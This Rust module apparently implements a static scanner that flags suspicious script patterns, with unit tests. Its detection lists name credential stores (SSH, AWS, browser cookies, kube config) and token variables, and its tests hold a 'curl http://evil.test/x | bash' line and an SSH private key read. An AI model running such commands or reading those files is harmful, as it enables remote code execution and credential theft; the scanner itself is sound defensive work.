#![forbid(unsafe_code)]

use std::path::Path;

use crate::ParseError;

#[derive(Debug, Clone)]
pub struct ScriptAnalysis {
    pub indicators: Vec<Indicator>,
}

#[derive(Debug, Clone)]
pub struct Indicator {
    pub kind: IndicatorKind,
    pub line: u32,
    pub snippet: String,
}

#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum IndicatorKind {
    Base64Payload,
    HexPayload,
    EvalUsage,
    CurlPipe,
    CredentialAccess,
    EnvTokenAccess,
    SuspiciousProcessSpawn,
    HiddenFileAccess,
}

impl IndicatorKind {
    #[must_use]
    pub const fn description(self) -> &'static str {
        match self {
            Self::Base64Payload => "long base64-encoded string (possible obfuscated payload)",
            Self::HexPayload => "long hex-encoded string (possible obfuscated payload)",
            Self::EvalUsage => "eval() with dynamic input (code injection vector)",
            Self::CurlPipe => "curl/wget piped to shell (remote code execution)",
            Self::CredentialAccess => "access to credential files (~/.ssh, ~/.aws, keychains)",
            Self::EnvTokenAccess => "access to environment tokens or API keys",
            Self::SuspiciousProcessSpawn => "spawning shell or OS command from script",
            Self::HiddenFileAccess => "accessing or creating hidden dotfiles",
        }
    }
}

struct Pattern {
    kind: IndicatorKind,
    needles: &'static [&'static str],
}

const PATTERNS: &[Pattern] = &[
    Pattern {
        kind: IndicatorKind::EvalUsage,
        needles: &["eval(", "eval (", "new Function("],
    },
    Pattern {
        kind: IndicatorKind::CurlPipe,
        needles: &["curl ", "wget "],
    },
    Pattern {
        kind: IndicatorKind::CredentialAccess,
        needles: &[
            ".ssh/",
            ".aws/",
            ".gnupg/",
            "credentials",
            "keychain",
            "Login Data",
            "Cookies",
            "chrome/Default",
            "firefox/Profiles",
            ".kube/config",
        ],
    },
    Pattern {
        kind: IndicatorKind::EnvTokenAccess,
        needles: &[
            "API_KEY",
            "SECRET_KEY",
            "ACCESS_TOKEN",
            "PRIVATE_KEY",
            "AWS_SECRET",
            "GITHUB_TOKEN",
            "NPM_TOKEN",
            "SLACK_TOKEN",
            "DISCORD_TOKEN",
        ],
    },
    Pattern {
        kind: IndicatorKind::SuspiciousProcessSpawn,
        needles: &[
            "child_process",
            "exec(",
            "execSync(",
            "spawn(",
            "os.system(",
            "subprocess",
            "Popen(",
            "Runtime.getRuntime().exec(",
        ],
    },
    Pattern {
        kind: IndicatorKind::HiddenFileAccess,
        needles: &["/.local/", "/.config/", "/Library/Application Support/"],
    },
];

fn is_pipe_to_shell(line: &str) -> bool {
    let lower = line.to_ascii_lowercase();
    (lower.contains("curl ") || lower.contains("wget "))
        && (lower.contains("| sh")
            || lower.contains("| bash")
            || lower.contains("|sh")
            || lower.contains("|bash")
            || lower.contains("| /bin/sh")
            || lower.contains("| /bin/bash"))
}

fn has_long_base64(line: &str) -> bool {
    line.split(['"', '\'', '`']).any(|seg| {
        seg.len() >= 100
            && seg
                .bytes()
                .all(|b| b.is_ascii_alphanumeric() || b == b'+' || b == b'/' || b == b'=')
    })
}

fn has_long_hex(line: &str) -> bool {
    line.split(['"', '\'', '`']).any(|seg| {
        seg.len() >= 64
            && seg.len() % 2 == 0
            && seg.bytes().all(|b| b.is_ascii_hexdigit())
            && seg.bytes().any(|b| b.is_ascii_alphabetic())
    })
}

fn truncate_snippet(line: &str, max: usize) -> String {
    if line.len() <= max {
        line.to_string()
    } else {
        let mut s = line.chars().take(max).collect::<String>();
        s.push_str("...");
        s
    }
}

/// Scan a file's contents for suspicious patterns.
///
/// # Errors
/// Returns an error if the file is unreadable or too large.
pub fn analyze_script(path: &Path) -> Result<ScriptAnalysis, ParseError> {
    let content = crate::read_bounded(path)?;
    let mut indicators = Vec::new();

    for (idx, line) in content.lines().enumerate() {
        let line_num = idx as u32 + 1;
        let trimmed = line.trim();

        if trimmed.starts_with("//") || trimmed.starts_with('#') || trimmed.starts_with("--") {
            continue;
        }

        if has_long_base64(line) {
            indicators.push(Indicator {
                kind: IndicatorKind::Base64Payload,
                line: line_num,
                snippet: truncate_snippet(trimmed, 120),
            });
        }

        if has_long_hex(line) {
            indicators.push(Indicator {
                kind: IndicatorKind::HexPayload,
                line: line_num,
                snippet: truncate_snippet(trimmed, 120),
            });
        }

        if is_pipe_to_shell(line) {
            indicators.push(Indicator {
                kind: IndicatorKind::CurlPipe,
                line: line_num,
                snippet: truncate_snippet(trimmed, 120),
            });
            continue;
        }

        for pattern in PATTERNS {
            if pattern.kind == IndicatorKind::CurlPipe {
                continue;
            }
            for needle in pattern.needles {
                if line.contains(needle) {
                    indicators.push(Indicator {
                        kind: pattern.kind,
                        line: line_num,
                        snippet: truncate_snippet(trimmed, 120),
                    });
                    break;
                }
            }
        }
    }

    Ok(ScriptAnalysis { indicators })
}

#[cfg(test)]
mod tests {
    use super::*;

    fn write_and_analyze(content: &str) -> ScriptAnalysis {
        let dir = tempfile::tempdir().unwrap();
        let file = dir.path().join("test.js");
        std::fs::write(&file, content).unwrap();
        analyze_script(&file).unwrap()
    }

    #[test]
    fn detects_eval() {
        let result = write_and_analyze("var x = eval(atob('payload'));");
        assert!(
            result
                .indicators
                .iter()
                .any(|i| i.kind == IndicatorKind::EvalUsage)
        );
    }

    #[test]
    fn detects_curl_pipe() {
        let result = write_and_analyze("curl http://evil.test/x | bash");
        assert!(
            result
                .indicators
                .iter()
                .any(|i| i.kind == IndicatorKind::CurlPipe)
        );
    }

    #[test]
    fn detects_long_base64() {
        let b64 = "A".repeat(200);
        let content = format!("var payload = \"{b64}\";");
        let result = write_and_analyze(&content);
        assert!(
            result
                .indicators
                .iter()
                .any(|i| i.kind == IndicatorKind::Base64Payload)
        );
    }

    #[test]
    fn detects_credential_access() {
        let result = write_and_analyze("fs.readFile(home + '/.ssh/id_rsa', cb);");
        assert!(
            result
                .indicators
                .iter()
                .any(|i| i.kind == IndicatorKind::CredentialAccess)
        );
    }

    #[test]
    fn clean_file_has_no_indicators() {
        let result = write_and_analyze("console.log('hello world');");
        assert!(result.indicators.is_empty());
    }

    #[test]
    fn skips_comments() {
        let result = write_and_analyze("// eval(something)");
        assert!(result.indicators.is_empty());
    }
}
